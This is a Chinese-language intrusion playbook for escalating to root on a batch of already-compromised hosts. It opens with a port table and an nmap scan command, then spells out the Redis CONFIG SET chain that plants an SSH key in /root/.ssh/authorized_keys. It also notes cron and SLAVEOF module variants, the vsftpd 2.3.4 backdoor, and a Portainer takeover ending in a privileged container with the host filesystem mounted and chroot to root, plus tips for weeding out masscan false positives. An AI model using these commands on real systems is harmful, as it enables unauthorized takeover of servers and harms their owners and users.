# 已持有一批宿主时的 root 近似端口普查

场景：手上有一批主机（GPU 服务面、面板、Docker 宿主），需要**一条直取 root 的捷径**，
而不是继续深挖某个应用的 API。先扫这张表，一轮定生死。

## 端口表（12 个，一次扫完）

```
6379,6380      Redis            ★首选：CONFIG SET dir + dbfilename 写 authorized_keys 或 cron = root
2375,2376      Docker 原生 API  ★次选：privileged 容器挂 / 逃逸
9000,9001      MinIO / Portainer 看 body 判，别只看端口
5000           Docker registry   有 push 权限 = 供应链进宿主
5432,3306      库               默认口令 / trust 认证 / COPY PROGRAM
27017,9200     Mongo / ES       未授权 = 数据面，不直接给 root
11211          Memcached
21,445,3389,5900  FTP/SMB/RDP/VNC  FTP 匿名 + writable = webshell；vsftpd 2.3.4 看 6200
8080,8888,8188,7860  已知服务面（复验用）
```

nmap 一条命令即可：`nmap -Pn -p6379,6380,5432,3306,27017,9000,9001,5000,11211,9200,2375,2376,21,445,3389,5900,8080,8888,8188,7860 --open -T4 <hosts>`

## Redis 是最想要的那条（判据 / 打点）

```bash
redis-cli -h T ping                      # PONG = 未授权
redis-cli -h T config set dir /root/.ssh
redis-cli -h T config set dbfilename authorized_keys
redis-cli -h T set x "\n\nssh-rsa AAAA...\n\n"
redis-cli -h T save
```

备用路径：写 `/var/spool/cron/root`（需知道用户名）；主从复制 RCE（`SLAVEOF` + 恶意模块）。
**`CONFIG` 被 rename 掉**时先 `COMMAND INFO CONFIG` 看，再试 `CONFIG GET dir` 报错回显确认是不是 Redis。

## 端口有开 ≠ 服务可用（判别四例，全部实测过）

| 现象 | 判定 |
|---|---|
| `/api/status` 回 `{"Version":"2.19.4","InstanceID":"…"}`，但 `/api/users/admin/check` 回**小写纯文本 `not found`** | 非 Portainer 服务端（agent 或诱饵）。真 Portainer 的错误是 JSON `{"message":…}` |
| 同上，`/api/users/admin/check` 回 **204** | 已有 admin |
| 回 **404**（空 body） | 未初始化，可 `POST /api/users/admin/init` |
| 回 **303** 且超时 | 初始化窗口被占/被拦，硬打会被拒 |

Portainer 拿到 admin 后：`POST /api/endpoints` 挂本地 socket，或直接 `POST /api/endpoints/1/docker/containers/create`
建 `privileged:true` + `-v /:/host` 容器 → `chroot /host` = 宿主 root。**这一步是「面板 → root」的唯一实心路径**，
面板本身只是壳。

## 大范围扫描的假阳性判别（GCP / GFE 惨案）

- `masscan` 出的 14,740 条命中里**端口分布均匀**（每个端口条数相近）= SYN 代理回包，不是真服务。
- 逐条做**协议层验证**再下结论：etcd 必须回 `{"etcdserver":…}`；kubelet 必须回 PodList；
  一律 400 / 空响应 = 代理噪音。实测 1,533 条实探 → 0 台真服务。
- **先验真伪再汇报**：把未判别的 masscan 结果写进战报是本类任务最常见的自我推翻来源。
